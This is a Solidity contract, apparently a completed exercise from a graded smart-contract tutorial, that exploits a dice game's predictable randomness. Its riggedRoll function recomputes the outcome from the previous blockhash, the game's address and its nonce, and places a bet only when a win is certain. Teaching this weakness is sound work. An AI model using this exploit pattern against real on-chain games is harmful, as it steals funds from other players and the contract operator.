pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether 
    // from the rigged contract to a specified address.
    function withdraw(address _addr, uint256 _amount) public onlyOwner() {
        require(_amount > 0, "Amount to send must be over 0");
        require(_amount <= address(this).balance, "Not enough to withdraw!");
        (bool isSucceeded, ) = payable(_addr).call{value: _amount}("");
        require(isSucceeded, "transfer failed");
    }

    function getNonce() public view returns (uint256) {
		return diceGame.nonce();
	}

    // Create the `riggedRoll()` function 
    // to predict the randomness in the DiceGame contract 
    // and only initiate a roll when it guarantees a win.
    function riggedRoll() public onlyOwner {
        require(address(this).balance >= .002 ether, "Not enough .002 ether");
        
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), getNonce()));
        uint256 roll = uint256(hash) % 16;

        if (roll <= 5) {
            diceGame.rollTheDice{value: .002 ether}();
        }
        else
        {
            revert("The outcome would be a loser");
        }
        
    }

    // Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable {}
}
